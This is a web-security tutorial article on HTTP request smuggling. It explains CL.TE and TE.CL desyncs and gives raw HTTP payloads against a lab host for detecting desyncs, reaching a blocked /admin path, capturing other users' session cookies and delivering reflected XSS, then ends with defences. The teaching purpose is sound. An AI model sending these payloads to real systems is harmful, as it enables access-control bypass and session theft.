---
title: "HTTP Request Smuggling: CL.TE, TE.CL, and Beyond"
description: "How conflicting Content-Length and Transfer-Encoding headers desynchronize proxies, and how smugglers exploit the gap to bypass controls and poison traffic."
category: "web-application"
date: 2026-03-01
tags: ["http-smuggling", "proxy", "desync"]
featured: false
draft: false
---

Request smuggling sounds exotic until you see how little it requires. It is not a parser exploit in the traditional sense; it is a disagreement about where one HTTP message ends and the next begins. Whenever a site sits behind a proxy, CDN, or load balancer, that disagreement can be weaponized.

## Overview

HTTP/1.1 is a text protocol whose framing is decided by headers. Two mechanisms compete: `Content-Length`, which declares the body size in bytes, and `Transfer-Encoding: chunked`, which sends the body as a sequence of sized chunks. When both appear, the specification gives `Transfer-Encoding` precedence. Real deployments do not always follow that rule.

A front end that honors `Content-Length` while the back end honors `Transfer-Encoding` produces a **CL.TE** desync. The reverse produces **TE.CL**. Because proxies reuse back-end connections for performance, bytes left in the stream by one request are prepended to the next request — which may belong to a different user entirely.

## How it works

A chunked body consists of hexadecimal size lines, chunk data, and a terminating zero-size chunk. In a CL.TE pair, the front end forwards only the number of bytes declared by `Content-Length`. The back end parses the same bytes as chunked, stops at the zero chunk, and leaves anything after it on the connection. If the attacker ends the body with a single `G`, the next request begins `GPOST / HTTP/1.1`, and the server reports an unrecognized method.

```http
POST / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

TE.CL reverses the mismatch. The front end sees chunked encoding and forwards the whole body, while the back end trusts a short `Content-Length` and treats the remainder as a pipelined request.

```http
POST / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

Defenses that block a literal duplicate header are often bypassed by obfuscating `Transfer-Encoding` — for example, pairing `Transfer-Encoding: chunked` with `Transfer-encoding: cow`, or abusing whitespace and case differences so that one parser ignores the header while the other honors it.

## Detecting the desync

The safest confirmation smuggles a request for a non-existent path, then checks whether the *next* request receives that response. The CL.TE probe below leaves `GET /404 HTTP/1.1` queued on the back end; replaying a normal request afterwards returns 404 instead of the expected page.

```http
POST / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

The TE.CL equivalent embeds `POST /404` inside a chunk and uses a short `Content-Length` so the back end treats it as a new request. Timing is another signal: a CL.TE pair may hang while the back end waits for chunk data that never arrives. When testing manually, disable tooling that automatically rewrites `Content-Length`.

## Exploiting the desync

**Bypassing front-end controls.** Suppose the proxy blocks `/admin`, but the back end accepts it from localhost. Smuggle the admin request with `Host: localhost`, and give it a final `Content-Length` so the victim's headers are absorbed into the smuggled body instead of corrupting the parse:

```http
POST / HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

**Revealing the front end.** Many proxies add headers such as `X-Forwarded-For` or a custom `X-...-IP`. Smuggling a search request that reflects its parameter mirrors the rewritten request back, exposing the header name. Sending that header with `127.0.0.1` then satisfies the back end's origin check.

**Capturing other users' requests.** A comment form whose `comment` parameter is last in the body can be smuggled with an inflated `Content-Length`. The next victim's entire request — headers included — is stored as the comment body, handing the attacker `Cookie: session=<REDACTED>` and full account access.

**Delivering reflected XSS.** If the application reflects `User-Agent` into a hidden form field, smuggle a request carrying `<script>alert(1)</script>` in that header. The next visitor receives the poisoned response and executes it; the attacker never needs to send a link.

## Detection and prevention

The durable fix is to make message framing unambiguous at every hop:

- Reject or normalize requests containing both `Content-Length` and `Transfer-Encoding`, duplicate framing headers, or malformed chunk sizes.
- Use the same HTTP stack and configuration at the edge and at the origin; inconsistent defaults are the root cause.
- Prefer HTTP/2 end-to-end, and disable back-end connection reuse where possible as a containment measure.
- Log discrepancies between what the front end forwards and what the back end parses; desync probes often surface as impossible methods or duplicate responses.
- Do not rely on WAF signatures alone. The parsers still disagree even when a payload is blocked.

## Key takeaways

Request smuggling is a trust-boundary bug inside your own infrastructure. Its impact depends on who receives the leftover bytes: front-end access controls, another user's session, or a victim's browser. Fix the parsing contract, not just the payloads.
